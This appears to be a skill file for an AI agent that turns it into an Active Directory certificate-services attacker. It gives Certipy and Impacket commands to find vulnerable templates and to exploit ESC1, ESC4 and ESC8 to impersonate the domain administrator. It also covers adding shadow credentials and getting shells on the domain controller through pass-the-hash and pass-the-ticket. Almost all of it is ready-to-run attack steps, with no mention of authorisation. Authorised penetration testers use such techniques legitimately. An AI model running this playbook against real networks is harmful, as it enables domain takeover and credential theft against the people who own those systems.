---
name: certipy
description: "Invoke this skill when targeting Active Directory to attack AD Certificate Services (ADCS). Certipy finds misconfigured certificate templates (ESC1-ESC8) and exploits them to get domain admin tickets."
---

# certipy: AD Certificate Services attacks (ADCS)

ADCS attacks are among the most impactful in AD environments (ESC1-ESC8).

## Step 1: Find vulnerable templates

```bash
# Enumerate all certificate templates
certipy find -u <user>@<domain> -p <password> -dc-ip <dc-ip>

# Find only vulnerable ones (ESC1-ESC8)
certipy find -u <user>@<domain> -p <password> -dc-ip <dc-ip> -vulnerable -stdout
```

## Step 2: Exploit by attack type

### ESC1 — Enroll + SAN (most common)
```bash
# Request cert for Domain Admin via SAN
certipy req -u <user>@<domain> -p <password> \
  -ca <CA-name> -template <vuln-template> \
  -upn administrator@<domain> -dc-ip <dc-ip>

# Authenticate with cert → get TGT + NT hash
certipy auth -pfx administrator.pfx -dc-ip <dc-ip>
```

### ESC4 — Write permissions on template
```bash
# Modify template to be vulnerable to ESC1
certipy template -u <user>@<domain> -p <password> \
  -template <template> -save-old -dc-ip <dc-ip>
# Then exploit as ESC1
```

### ESC8 — NTLM relay to AD CS HTTP endpoint
```bash
# Start relay to CA web enrollment
impacket-ntlmrelayx -t http://<ca-server>/certsrv/certfnsh.asp \
  -smb2support --adcs --template DomainController
# Trigger auth with Responder or printerbug
```

## Shadow credentials (alternative DA path)

```bash
# Add shadow credential to target machine account
certipy shadow auto -u <user>@<domain> -p <password> \
  -account <target-computer>$ -dc-ip <dc-ip>
```

## Post-exploitation

```bash
# Use NT hash from certipy auth → pass-the-hash
impacket-psexec administrator@<dc-ip> -hashes :<nt-hash>
# Or get TGT → pass-the-ticket
export KRB5CCNAME=administrator.ccache
impacket-psexec -k -no-pass administrator@<dc-ip>
```
